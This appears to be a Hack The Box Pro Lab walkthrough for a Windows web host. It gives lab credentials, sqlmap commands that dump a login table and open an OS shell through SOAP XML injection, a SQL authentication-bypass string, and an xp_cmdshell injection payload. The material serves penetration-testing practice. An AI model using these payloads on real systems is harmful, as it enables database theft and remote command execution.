# 5. 172.16.1.24 (WEB WIN01)   Part 1

> Imported from `/tmp/opencode/htb_archives/pro/Offshore/Offshore/1. CORP/5. 172.16.1.24 (WEB-WIN01) - Part 1.pdf`
> Category: `web`

## Page 1

172.16.1.24 (WEB-WIN01) - Part 1

172.16.1.24 (WEB-WIN01) - Part 1

the following credentials found in WS-02 can be used in authenticating the web /login directory

 svc_iis:Vintage!


Sql Injection (Authentication Bypass)

Theres a login page asking for username and password




   sqlmap
   It is vulnerable to sql injection. I quickly ran sqlmap to test and dump the database


 sqlmap -u 'http://10.10.110.124/login' --form --dbs --batch --level 4 --
 risk 3 --dbms=mssql --headers="Authorization: Basic
 c3ZjX2lpczpWaW50YWdlIQ==" --tamper=charencode

## Page 2

sqlmap -u 'http://10.10.110.124/login' --form -D Users -T Logins --dump -C
 username,password --batch --level 4 --risk 3 --dbms=mssql --
 headers="Authorization: Basic c3ZjX2lpczpWaW50YWdlIQ==" --
 tamper=charencode




   SQLi authentication bypass
   we can also do authentication bypass by entering ' or '1'='1'-- - in username and password
   form. We can see this page upon logging in




SOAP XML Injection with sqlmap

found a weird request is being sent here view-
source:http://10.10.110.124/Scripts/dashboardScript.js

## Page 3

install a burp extension called WSDLer




Intercept the request, don forget to add ?WSDL at the end of the url and parse WSDL

## Page 4

Copy the request and use sqlmap to test the request


 sqlmap -r soap3.req --batch --level 4 --risk 3 --dbms=mssql --dbs -p
 'tem:author' --os-shell




We now have a shell on 172.16.1.15 SQL01

SOAP XML Injection manually

## Page 5

Check if xp_cmdshell is enabled since we know it is running mssql in the backend.


 ');EXEC xp_cmdshell 'cmd /c ping 10.10.14.5';--+
